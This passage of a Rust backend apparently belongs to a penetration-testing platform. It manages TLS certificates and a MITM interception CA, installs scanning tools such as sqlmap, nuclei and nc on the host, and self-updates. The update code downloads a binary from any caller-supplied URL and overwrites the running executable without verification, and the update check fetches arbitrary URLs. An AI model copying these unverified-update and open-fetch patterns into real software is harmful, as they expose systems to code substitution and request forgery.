        .ok()?;
    let (_, cert) = x509_parser::parse_x509_certificate(&der).ok()?;
    Some(
        cert.validity()
            .not_after
            .to_rfc2822()
            .unwrap_or_else(|_| "unknown".into()),
    )
}

pub async fn tls_status(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let certs = state.db.count("biz_tls_cert", "", &[]).unwrap_or(0);
    let pending_acme = state.db.query_i64("SELECT COUNT(*) FROM biz_tls_cert WHERE kind = 'acme' AND status = 'pending_validation'", &[]).unwrap_or(0);
    json_ok(RuoYi::ok_data(json!({
        "mitmProxy": crate::mitm::proxy_status(&state),
        "caReady": state.mitm.ca_pem.lock().is_some() || state.config.data_dir.join("mitm").join("ca.pem").exists(),
        "certificates": certs,
        "pendingAcmeOrders": pending_acme,
        "httpsTermination": "Cloudflare Tunnel（后端本地 HTTP，公网由 Tunnel 终结 TLS）"
    })))
}

pub async fn tls_selfsigned(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let domain = body_str(&body, "domain");
    if domain.is_empty() {
        return Err(ApiError::bad_request("domain 不能为空"));
    }
    let name = {
        let n = body_str(&body, "name");
        if n.is_empty() {
            format!("selfsigned-{domain}")
        } else {
            n
        }
    };
    let key =
        rcgen::KeyPair::generate().map_err(|e| ApiError::error(format!("生成密钥失败: {e}")))?;
    let params = rcgen::CertificateParams::new(vec![domain.clone()])
        .map_err(|e| ApiError::error(format!("构造证书参数失败: {e}")))?;
    let cert = params
        .self_signed(&key)
        .map_err(|e| ApiError::error(format!("签发证书失败: {e}")))?;
    let cert_pem = cert.pem();
    let key_pem = key.serialize_pem();
    let not_after = parse_cert_not_after(&cert_pem).unwrap_or_else(|| "unknown".into());
    let id = state
        .db
        .insert(
            "biz_tls_cert",
            &[
                ("name", json!(name)),
                ("kind", json!("selfsigned")),
                ("domain", json!(domain)),
                ("cert_pem", json!(cert_pem)),
                ("key_pem", json!(key_pem)),
                ("not_after", json!(not_after)),
                ("status", json!("active")),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "自签证书已生成",
        json!({ "certId": id, "domain": domain, "notAfter": not_after, "certPem": cert_pem, "keyPem": key_pem }),
    ))
}

pub async fn tls_import(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let cert_pem = body_str(&body, "certPem");
    let key_pem = body_str(&body, "keyPem");
    if !cert_pem.contains("BEGIN CERTIFICATE") || !key_pem.contains("PRIVATE KEY") {
        return Err(ApiError::bad_request("certPem/keyPem 必须是合法 PEM 文本"));
    }
    let not_after =
        parse_cert_not_after(&cert_pem).ok_or_else(|| ApiError::bad_request("无法解析证书内容"))?;
    let domain = body_str(&body, "domain");
    let name = {
        let n = body_str(&body, "name");
        if n.is_empty() {
            "imported-cert".into()
        } else {
            n
        }
    };
    let id = state
        .db
        .insert(
            "biz_tls_cert",
            &[
                ("name", json!(name)),
                ("kind", json!("imported")),
                ("domain", json!(domain)),
                ("cert_pem", json!(cert_pem)),
                ("key_pem", json!(key_pem)),
                ("not_after", json!(not_after)),
                ("status", json!("active")),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "证书已导入",
        json!({ "certId": id, "notAfter": not_after }),
    ))
}

/// POST /business/tls/acme — 创建 ACME（DNS-01）订单：返回挑战记录，验证完成后调用 complete 提交证书
pub async fn tls_acme(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let domain = body_str(&body, "domain");
    if domain.is_empty() {
        return Err(ApiError::bad_request("domain 不能为空"));
    }
    let challenge = uuid::Uuid::new_v4().simple().to_string()[..24].to_string();
    let id = state
        .db
        .insert(
            "biz_tls_cert",
            &[
                ("name", json!(format!("acme-{domain}"))),
                ("kind", json!("acme")),
                ("domain", json!(domain)),
                ("cert_pem", json!("")),
                ("key_pem", json!(challenge)),
                ("not_after", json!("")),
                ("status", json!("pending_validation")),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "ACME 订单已创建（DNS-01）",
        json!({
            "orderId": id,
            "domain": domain,
            "challengeToken": challenge,
            "dnsRecord": format!("_acme-challenge.{domain}"),
            "dnsValue": challenge,
            "status": "pending_validation",
            "next": format!("完成 DNS 验证后调用 POST /business/tls/acme/{id}/complete 提交签发的证书")
        }),
    ))
}

pub async fn tls_acme_complete(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(cert_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT kind, status FROM biz_tls_cert WHERE cert_id = ?",
            &[json!(cert_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("ACME 订单不存在"));
    };
    if row["kind"].as_str() != Some("acme") {
        return Err(ApiError::bad_request("该记录不是 ACME 订单"));
    }
    let cert_pem = body_str(&body, "certPem");
    let key_pem = body_str(&body, "keyPem");
    if !cert_pem.contains("BEGIN CERTIFICATE") || !key_pem.contains("PRIVATE KEY") {
        return Err(ApiError::bad_request("certPem/keyPem 必须是合法 PEM 文本"));
    }
    let not_after =
        parse_cert_not_after(&cert_pem).ok_or_else(|| ApiError::bad_request("无法解析证书内容"))?;
    state
        .db
        .update(
            "biz_tls_cert",
            "cert_id",
            cert_id,
            &[
                ("cert_pem", json!(cert_pem)),
                ("key_pem", json!(key_pem)),
                ("not_after", json!(not_after)),
                ("status", json!("active")),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "ACME 订单已完成，证书已生效",
        json!({ "certId": cert_id, "notAfter": not_after }),
    ))
}

pub async fn tls_cert_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json("SELECT cert_id AS certId, name, kind, domain, not_after AS notAfter, status, create_time AS createTime FROM biz_tls_cert ORDER BY cert_id DESC", &[])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn tls_ca_pem(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> Result<Response, ApiError> {
    require(&user, "business:task:query")?;
    let (ca_pem, _) = crate::mitm::ensure_ca(&state)?;
    Ok((
        StatusCode::OK,
        [
            (CONTENT_TYPE, "application/x-pem-file"),
            (
                CONTENT_DISPOSITION,
                "attachment; filename=\"ruoyi-mitm-ca.pem\"",
            ),
        ],
        ca_pem.into_bytes(),
    )
        .into_response())
}

pub async fn tls_settings_get(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let v = state
        .db
        .config_by_key("biz.tls.settings")
        .ok()
        .flatten()
        .and_then(|s| serde_json::from_str::<Value>(&s).ok())
        .unwrap_or_else(|| json!({ "enabled": false, "domain": "", "note": "HTTPS 终结由 Cloudflare Tunnel 提供；此处管理证书与 MITM CA" }));
    json_ok(RuoYi::ok_data(v))
}

pub async fn tls_settings_put(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let val = body.to_string();
    let exists = state
        .db
        .query_one(
            "SELECT config_id AS id FROM sys_config WHERE config_key = 'biz.tls.settings'",
            &[],
        )
        .map_err(db_err)?;
    if exists.is_some() {
        state
            .db
            .execute(
                "UPDATE sys_config SET config_value = ? WHERE config_key = 'biz.tls.settings'",
                &[json!(val)],
            )
            .map_err(db_err)?;
    } else {
        state
            .db
            .insert(
                "sys_config",
                &[
                    ("config_name", json!("TLS 设置")),
                    ("config_key", json!("biz.tls.settings")),
                    ("config_value", json!(val)),
                    ("config_type", json!("N")),
                    ("create_by", json!(user.user_name)),
                    ("create_time", json!(now_string())),
                ],
            )
            .map_err(db_err)?;
    }
    json_ok(RuoYi::ok_msg("TLS 设置已保存"))
}

pub async fn tls_restart(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    json_ok(RuoYi::ok_msg(
        "配置已生效：HTTPS 由 Cloudflare Tunnel 终结，后端无需重启",
    ))
}

// ==================== 宿主环境安装/修复（hostenv jobs）与 hostd ====================

async fn probe_tool(tool: &str) -> Option<String> {
    if tool == "bash" && cfg!(windows) {
        let exists = std::path::Path::new(r"C:\Program Files\Git\bin\bash.exe").exists();
        return if exists {
            Some("Git Bash".into())
        } else {
            None
        };
    }
    let mut cmd = tokio::process::Command::new(tool);
    cmd.arg("--version")
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    if let Ok(Ok(out)) = tokio::time::timeout(Duration::from_millis(1500), cmd.output()).await {
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let first = text
            .lines()
            .next()
            .unwrap_or("")
            .trim()
            .chars()
            .take(100)
            .collect::<String>();
        if out.status.success() || !first.is_empty() {
            return Some(first);
        }
    }
    None
}

/// 生成 APT 镜像源临时文件并返回 apt 的 -o 选项；无法识别发行版时返回 None。
fn apt_mirror_opts(preset: &str) -> Option<String> {
    let base = match preset {
        "tencent" => "https://mirrors.cloud.tencent.com",
        "tuna" => "https://mirrors.tuna.tsinghua.edu.cn",
        _ => return None,
    };
    let os_release = std::fs::read_to_string("/etc/os-release").ok()?;
    let mut id = String::new();
    let mut codename = String::new();
    for line in os_release.lines() {
        if let Some(v) = line.strip_prefix("ID=") {
            id = v.trim().trim_matches('"').to_ascii_lowercase();
        } else if let Some(v) = line.strip_prefix("VERSION_CODENAME=") {
            codename = v.trim().trim_matches('"').to_string();
        } else if let Some(v) = line.strip_prefix("UBUNTU_CODENAME=") {
            if codename.is_empty() {
                codename = v.trim().trim_matches('"').to_string();
            }
        }
    }
    if id.is_empty() || codename.is_empty() {
        return None;
    }
    let distro = match id.as_str() {
        "ubuntu" => "ubuntu",
        "debian" => "debian",
        "kali" => "kali",
        _ => return None,
    };
    let path = std::env::temp_dir().join("ruoyi-install-sources.list");
    let content = format!("deb {base}/{distro} {codename} main restricted universe multiverse\n");
    std::fs::write(&path, content).ok()?;
    let p = path.to_string_lossy().replace(' ', "\\ ");
    Some(format!(
        "-o Dir::Etc::sourcelist={p} -o Dir::Etc::sourceparts=- -o APT::Get::List-Cleanup=0"
    ))
}

/// 读取装机代理 / 安装源设置，返回 (安装命令, 需注入的环境变量)。
fn apply_install_settings(state: &AppState, cmdline: String) -> (String, Vec<(String, String)>) {
    let (proxy, apt, pypi) = {
        let st = state.settings.lock();
        (
            st.get("biz.install.proxy").cloned().unwrap_or_default(),
            st.get("biz.install.apt").cloned().unwrap_or_default(),
            st.get("biz.install.pypi").cloned().unwrap_or_default(),
        )
    };
    let mut envs: Vec<(String, String)> = Vec::new();
    let proxy = proxy.trim().to_string();
    if !proxy.is_empty() {
        for k in [
            "HTTP_PROXY",
            "HTTPS_PROXY",
            "ALL_PROXY",
            "http_proxy",
            "https_proxy",
            "all_proxy",
        ] {
            envs.push((k.to_string(), proxy.clone()));
        }
    }
    let pypi_url = match pypi.as_str() {
        "tencent" => Some("https://mirrors.cloud.tencent.com/pypi/simple"),
        "tuna" => Some("https://pypi.tuna.tsinghua.edu.cn/simple"),
        _ => None,
    };
    if let Some(url) = pypi_url {
        envs.push(("PIP_INDEX_URL".into(), url.to_string()));
        envs.push(("PIP_EXTRA_INDEX_URL".into(), url.to_string()));
    }
    let mut cmd = cmdline;
    if let Some(prefix) = apt_mirror_opts(&apt) {
        if cmd.contains("apt-get") {
            cmd = cmd.replacen("apt-get", &format!("apt-get {prefix}"), 1);
        } else if cmd.starts_with("apt ") {
            cmd = cmd.replacen("apt", &format!("apt {prefix}"), 1);
        }
    }
    (cmd, envs)
}

/// 把「装机代理 / PyPI 镜像」设置转成宿主工具安装器选项。
fn host_install_opts(state: &AppState) -> crate::host_install::InstallOpts {
    let (proxy, pypi) = {
        let st = state.settings.lock();
        (
            st.get("biz.install.proxy").cloned().unwrap_or_default(),
            st.get("biz.install.pypi").cloned().unwrap_or_default(),
        )
    };
    let mut opts = crate::host_install::InstallOpts::from_env();
    let proxy = proxy.trim().to_string();
    if !proxy.is_empty() {
        opts.proxy = Some(proxy);
    }
    let pypi_url = match pypi.as_str() {
        "tencent" => Some("https://mirrors.cloud.tencent.com/pypi/simple"),
        "tuna" => Some("https://pypi.tuna.tsinghua.edu.cn/simple"),
        _ => None,
    };
    if let Some(url) = pypi_url {
        opts.extra_env
            .push(("PIP_INDEX_URL".into(), url.to_string()));
        opts.extra_env
            .push(("PIP_EXTRA_INDEX_URL".into(), url.to_string()));
    }
    opts
}

async fn run_host_job(state: AppState, job_id: i64, tool: String, action: String) {
    let _ = state.db.update(
        "biz_host_job",
        "job_id",
        job_id,
        &[
            ("status", json!("running")),
            ("log", json!(format!("开始{action} {tool}…"))),
        ],
    );
    tokio::time::sleep(Duration::from_millis(30)).await;
    let already = crate::hostenv::find_tool(&tool)
        .map(crate::hostenv::tool_available)
        .unwrap_or(false);
    let probed = if already {
        Some("已可用".to_string())
    } else {
        probe_tool(&tool).await
    };
    let (status, log) = if let Some(ver) = probed {
        ("done", format!("工具已存在：{tool}（{ver}），无需安装"))
    } else if state.config.allow_install && !state.config.host_install_cmd.is_empty() {
        // 自定义安装命令模板优先（保留原有行为）
        let cmdline = state.config.host_install_cmd.replace("{tool}", &tool);
        let (cmdline, install_envs) = apply_install_settings(&state, cmdline);
        let mut cmd = if cfg!(windows) {
            let mut c = tokio::process::Command::new("cmd.exe");
            c.arg("/C").arg(&cmdline);
            c
        } else {
            let mut c = tokio::process::Command::new("bash");
            c.arg("-lc").arg(&cmdline);
            c
        };
        for (k, v) in &install_envs {
            cmd.env(k, v);
        }
        match tokio::time::timeout(Duration::from_secs(300), cmd.output()).await {
            Ok(Ok(out)) => {
                let text = format!(
                    "{}{}",
                    String::from_utf8_lossy(&out.stdout),
                    String::from_utf8_lossy(&out.stderr)
                );
                let tail: String = text
                    .chars()
                    .rev()
                    .take(1500)
                    .collect::<String>()
                    .chars()
                    .rev()
                    .collect();
                if out.status.success() {
                    ("done", format!("安装命令执行成功：{cmdline}\n{tail}"))
                } else {
                    (
                        "failed",
                        format!("安装命令退出码 {:?}：{cmdline}\n{tail}", out.status.code()),
                    )
                }
            }
            Ok(Err(e)) => ("failed", format!("无法执行安装命令：{e}")),
            Err(_) => ("failed", format!("安装命令超时（300s）：{cmdline}")),
        }
    } else if state.config.allow_install {
        let opts = host_install_opts(&state);
        match crate::host_install::install_tool(&tool, opts).await {
            Ok(msg) => ("done", format!("安装完成：{msg}")),
            Err(e) => ("failed", format!("安装失败：{e}")),
        }
    } else {
        (
            "failed",
            format!(
                "未找到工具 {tool}；未开启自动安装（设置 RUOYI_ALLOW_INSTALL=true 后可由宿主执行器按内置配方自动安装）"
            ),
        )
    };
    let _ = state.db.update(
        "biz_host_job",
        "job_id",
        job_id,
        &[
            ("status", json!(status)),
            ("log", json!(log)),
            ("finished_at", json!(now_string())),
        ],
    );
}

pub(crate) async fn create_host_job(
    state: &AppState,
    tool: &str,
    action: &str,
) -> Result<i64, ApiError> {
    let tool = tool.trim().to_lowercase();
    if tool.is_empty()
        || tool.len() > 64
        || !tool
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '+')
    {
        return Err(ApiError::bad_request("tool 名称非法"));
    }
    let id = state
        .db
        .insert(
            "biz_host_job",
            &[
                ("tool", json!(tool)),
                (
                    "action",
                    json!(if action.is_empty() { "install" } else { action }),
                ),
                ("status", json!("queued")),
                ("log", json!("")),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    let st = state.clone();
    let t = tool.clone();
    let a = if action.is_empty() {
        "install".to_string()
    } else {
        action.to_string()
    };
    tokio::spawn(async move {
        run_host_job(st, id, t, a).await;
    });
    Ok(id)
}

pub async fn hostenv_install(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let tool = body_str(&body, "tool");
    let action = body_str(&body, "action");
    let id = create_host_job(&state, &tool, &action).await?;
    json_ok(RuoYi::ok_msg_data(
        "安装任务已入队",
        json!({ "jobId": id, "status": "queued" }),
    ))
}

pub async fn hostenv_install_batch(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let tools: Vec<String> = body
        .get("tools")
        .and_then(|v| v.as_array())
        .map(|arr| {
            arr.iter()
                .filter_map(|x| x.as_str().map(|s| s.to_string()))
                .collect()
        })
        .unwrap_or_default();
    if tools.is_empty() {
        return Err(ApiError::bad_request("tools 不能为空"));
    }
    let mut ids = Vec::new();
    let mut started = Vec::new();
    let mut skipped = Vec::new();
    for t in tools {
        match create_host_job(&state, &t, "install").await {
            Ok(id) => {
                ids.push(id);
                started.push(json!({
                    "job_id": id,
                    "jobId": id,
                    "tool_id": t,
                    "toolId": t,
                    "tool_name": t,
                    "toolName": t,
                    "state": "queued"
                }));
            }
            Err(e) => skipped.push(json!({ "tool_id": t, "toolId": t, "reason": e.msg })),
        }
    }
    json_ok(RuoYi::ok_msg_data(
        &format!("已入队 {} 个安装任务", ids.len()),
        json!({ "jobIds": ids, "started": started, "skipped": skipped }),
    ))
}

pub async fn hostenv_job_get(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(job_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let Some(row) = state
        .db
        .query_one("SELECT job_id AS jobId, tool, action, status, log, create_time AS createTime, finished_at AS finishedAt FROM biz_host_job WHERE job_id = ?", &[json!(job_id)])
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("作业不存在"));
    };
    json_ok(RuoYi::ok_data(row))
}

pub async fn hostenv_cancel(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(job_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT status FROM biz_host_job WHERE job_id = ?",
            &[json!(job_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("作业不存在"));
    };
    if matches!(
        row["status"].as_str(),
        Some("done") | Some("failed") | Some("cancelled")
    ) {
        return json_ok(RuoYi::ok_msg("作业已结束，无需取消"));
    }
    state
        .db
        .update(
            "biz_host_job",
            "job_id",
            job_id,
            &[
                ("status", json!("cancelled")),
                ("log", json!("运营者取消")),
                ("finished_at", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("作业已取消"))
}

pub async fn hostenv_proxy_check(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let proxy_url = body_str(&body, "proxyUrl");
    if proxy_url.is_empty() {
        return Err(ApiError::bad_request("proxyUrl 不能为空"));
    }
    let (host, port) = parse_host_port(&proxy_url, 8080);
    match tcp_check(&host, port, 3000).await {
        Ok(ms) => json_ok(RuoYi::ok_data(
            json!({ "ok": true, "latencyMs": ms, "detail": format!("{host}:{port} 可达") }),
        )),
        Err(e) => json_ok(RuoYi::ok_data(json!({ "ok": false, "detail": e }))),
    }
}

pub async fn host_fix_get(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let tools = [
        "bash",
        "curl",
        "python3",
        "node",
        "git",
        "nmap",
        "sqlmap",
        "nuclei",
        "ffuf",
        "subfinder",
        "httpx",
        "jq",
        "openssl",
        "nc",
    ];
    let mut missing = Vec::new();
    for t in tools {
        if probe_tool(t).await.is_none() {
            missing.push(t);
        }
    }
    json_ok(RuoYi::ok_data(json!({
        "missing": missing,
        "autoInstallEnabled": state.config.allow_install,
        "installCmdTemplate": state.config.host_install_cmd,
        "suggestion": if missing.is_empty() { "宿主工具齐全" } else { "可调用 POST /business/hostenv/fix 生成安装作业，或按提示在宿主机安装缺失工具" }
    })))
}

pub async fn host_fix_create(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let tools: Vec<String> = match body.get("tools").and_then(|v| v.as_array()) {
        Some(arr) if !arr.is_empty() => arr
            .iter()
            .filter_map(|x| x.as_str().map(|s| s.to_string()))
            .collect(),
        _ => {
            let mut missing = Vec::new();
            for t in [
                "bash",
                "curl",
                "python3",
                "node",
                "git",
                "nmap",
                "sqlmap",
                "nuclei",
                "ffuf",
                "subfinder",
                "httpx",
                "jq",
                "openssl",
                "nc",
            ] {
                if probe_tool(t).await.is_none() {
                    missing.push(t.to_string());
                }
            }
            missing
        }
    };
    if tools.is_empty() {
        return json_ok(RuoYi::ok_msg_data(
            "没有缺失工具，无需修复",
            json!({ "jobIds": [] }),
        ));
    }
    let mut ids = Vec::new();
    for t in &tools {
        if let Ok(id) = create_host_job(&state, t, "fix").await {
            ids.push(id);
        }
    }
    json_ok(RuoYi::ok_msg_data(
        &format!("已为 {} 个缺失工具创建修复作业", ids.len()),
        json!({ "jobIds": ids, "tools": tools }),
    ))
}

pub async fn hostd_status(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let jobs = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_host_job", &[])
        .unwrap_or(0);
    let running = state
        .db
        .query_i64(
            "SELECT COUNT(*) FROM biz_host_job WHERE status IN ('queued','running')",
            &[],
        )
        .unwrap_or(0);
    let hd = crate::hostenv::hostd_info(&state);
    json_ok(RuoYi::ok_data(json!({
        "mode": hd["mode"],
        "hostdEnabled": state.config.hostd_enabled,
        "running": hd["running"],
        "banner": hd["banner"],
        "socket": hd["socket"],
        "binary": hd["binary"],
        "hostname": std::env::var("COMPUTERNAME").or_else(|_| std::env::var("HOSTNAME")).unwrap_or_else(|_| "ruoyi-host".into()),
        "os": std::env::consts::OS,
        "arch": std::env::consts::ARCH,
        "pid": std::process::id(),
        "jobs": { "total": jobs, "running": running },
        "note": hd["note"]
    })))
}

// ==================== 自更新 ====================

fn semver_gt(a: &str, b: &str) -> bool {
    let parse = |s: &str| -> Vec<u64> {
        s.trim_start_matches('v')
            .split(['.', '-'])
            .filter_map(|p| p.parse::<u64>().ok())
            .collect()
    };
    let (va, vb) = (parse(a), parse(b));
    for i in 0..va.len().max(vb.len()) {
        let x = va.get(i).copied().unwrap_or(0);
        let y = vb.get(i).copied().unwrap_or(0);
        if x != y {
            return x > y;
        }
    }
    false
}

pub async fn update_check(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let current = env!("CARGO_PKG_VERSION").to_string();
    let url = q
        .get("url")
        .cloned()
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| state.config.update_url.clone());
    if url.is_empty() {
        return json_ok(RuoYi::ok_data(json!({
            "currentVersion": current,
            "latestVersion": current,
            "updateAvailable": false,
            "configured": false,
            "note": "未配置更新检查地址（设置 RUOYI_UPDATE_URL 或传 ?url=，返回 {version,url,notes} JSON）"
        })));
    }
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .build()
        .map_err(|e| ApiError::error(e.to_string()))?;
    let resp = client
        .get(&url)
        .send()
        .await
        .map_err(|e| ApiError::error(format!("检查更新失败: {e}")))?;
    if !resp.status().is_success() {
        return Err(ApiError::error(format!(
            "更新服务返回 HTTP {}",
            resp.status().as_u16()
        )));
    }
    let v: Value = resp
        .json()
        .await
        .map_err(|e| ApiError::error(format!("更新信息非 JSON: {e}")))?;
    let latest = v["version"].as_str().unwrap_or(&current).to_string();
    let available = semver_gt(&latest, &current);
    json_ok(RuoYi::ok_data(json!({
        "currentVersion": current,
        "latestVersion": latest,
        "updateAvailable": available,
        "configured": true,
        "notes": v["notes"].clone(),
        "downloadUrl": v["url"].clone()
    })))
}

pub async fn update_apply(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let url = body_str(&body, "url");
    if url.is_empty() {
        return Err(ApiError::bad_request(
            "url 不能为空（release 信息中的二进制下载地址）",
        ));
    }
    let version = {
        let v = body_str(&body, "version");
        if v.is_empty() { "latest".into() } else { v }
    };
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(120))
        .build()
        .map_err(|e| ApiError::error(e.to_string()))?;
    let resp = client
        .get(&url)
        .send()
        .await
        .map_err(|e| ApiError::error(format!("下载更新失败: {e}")))?;
    if !resp.status().is_success() {
        return Err(ApiError::error(format!(
            "下载更新返回 HTTP {}",
            resp.status().as_u16()
        )));
    }
    let bytes = resp
        .bytes()
        .await
        .map_err(|e| ApiError::error(e.to_string()))?;
    let dir = state.config.data_dir.join("updates").join(&version);
    std::fs::create_dir_all(&dir).map_err(|e| ApiError::error(format!("创建更新目录失败: {e}")))?;
    let file = dir.join("ruoyi-download.bin");
    std::fs::write(&file, &bytes).map_err(|e| ApiError::error(format!("写入更新包失败: {e}")))?;
    let mut status = "downloaded";
    let mut detail = format!("已下载 {} 字节到 {}", bytes.len(), file.display());
    if state.config.update_exec {
        if let Ok(exe) = std::env::current_exe() {
            let backup = exe.with_extension("bak");
            let _ = std::fs::copy(&exe, &backup);
            match std::fs::copy(&file, &exe) {
                Ok(_) => {
                    status = "installed";
                    detail = format!(
                        "已备份到 {} 并替换当前二进制；重启进程后生效",
                        backup.display()
                    );
                }
                Err(e) => {
                    detail = format!("{detail}；替换当前二进制失败（可能正在运行）：{e}");
                }
            }
        }
    } else {
        detail =
            format!("{detail}；未开启自动替换（设置 RUOYI_UPDATE_EXEC=true 可替换当前二进制）");
    }
    let id = state
        .db
        .insert(
            "biz_update_history",
            &[
                ("version", json!(version)),
                ("url", json!(url)),
                ("status", json!(status)),
                ("detail", json!(detail)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "更新包已处理",
        json!({ "updateId": id, "version": version, "bytes": bytes.len(), "status": status, "detail": detail }),
    ))
}

pub async fn update_rollback(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let last = state
        .db
        .query_one("SELECT update_id AS id, version, status, detail FROM biz_update_history ORDER BY update_id DESC LIMIT 1", &[])
        .map_err(db_err)?;
    let Some(row) = last else {
        return json_ok(RuoYi::ok_msg_data(
            "没有可回滚的更新记录",
            json!({ "rolledBack": false }),
        ));
    };
    let mut detail = String::from("未开启自动替换（RUOYI_UPDATE_EXEC=false），仅记录回滚请求");
    if state.config.update_exec {
        if let Ok(exe) = std::env::current_exe() {
            let backup = exe.with_extension("bak");
            if backup.exists() {
                detail = match std::fs::copy(&backup, &exe) {
                    Ok(_) => "已从 .bak 恢复上一版本二进制，重启后生效".into(),
                    Err(e) => format!("恢复备份失败（可能正在运行）：{e}"),
                };
            } else {
                detail = "未找到 .bak 备份文件".into();
            }
        }
    }
    let id = state
        .db
        .insert(
            "biz_update_history",
            &[
                ("version", row["version"].clone()),
                ("url", json!("")),
                ("status", json!("rollback")),
                ("detail", json!(detail)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "回滚已处理",
        json!({ "updateId": id, "rolledBack": state.config.update_exec, "detail": detail }),
    ))
}

pub async fn update_proxy_test(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let proxy_url = body_str(&body, "proxyUrl");
    if proxy_url.is_empty() {
        return Err(ApiError::bad_request("proxyUrl 不能为空"));
    }
    let (host, port) = parse_host_port(&proxy_url, 8080);
    match tcp_check(&host, port, 3000).await {
        Ok(ms) => json_ok(RuoYi::ok_data(json!({ "ok": true, "latencyMs": ms }))),
        Err(e) => json_ok(RuoYi::ok_data(json!({ "ok": false, "detail": e }))),
    }
}

// ==================== i18n ====================

const LOCALES: &[(&str, &str)] = &[
    ("zh-CN", include_str!("../../assets/locales/zh-CN.json")),
    ("en-US", include_str!("../../assets/locales/en-US.json")),
    ("ja-JP", include_str!("../../assets/locales/ja-JP.json")),
    ("ko-KR", include_str!("../../assets/locales/ko-KR.json")),
    ("ru-RU", include_str!("../../assets/locales/ru-RU.json")),
];

fn locale_messages(lang: &str) -> (&'static str, Value) {
    let normalized = lang.trim().to_ascii_lowercase();
    let pick = LOCALES
        .iter()
        .find(|(code, _)| code.eq_ignore_ascii_case(lang.trim()))
        .or_else(|| {
            LOCALES.iter().find(|(code, _)| {
                let prefix = code.split('-').next().unwrap_or("").to_ascii_lowercase();
                normalized.starts_with(&prefix)
            })
        })
        .unwrap_or(&LOCALES[0]);
    (
        pick.0,
        serde_json::from_str(pick.1).unwrap_or_else(|_| json!({})),
    )
}

/// 供设置页聚合返回的语言列表。
pub fn i18n_locale_list() -> Vec<String> {
    LOCALES.iter().map(|(c, _)| c.to_string()).collect()
}

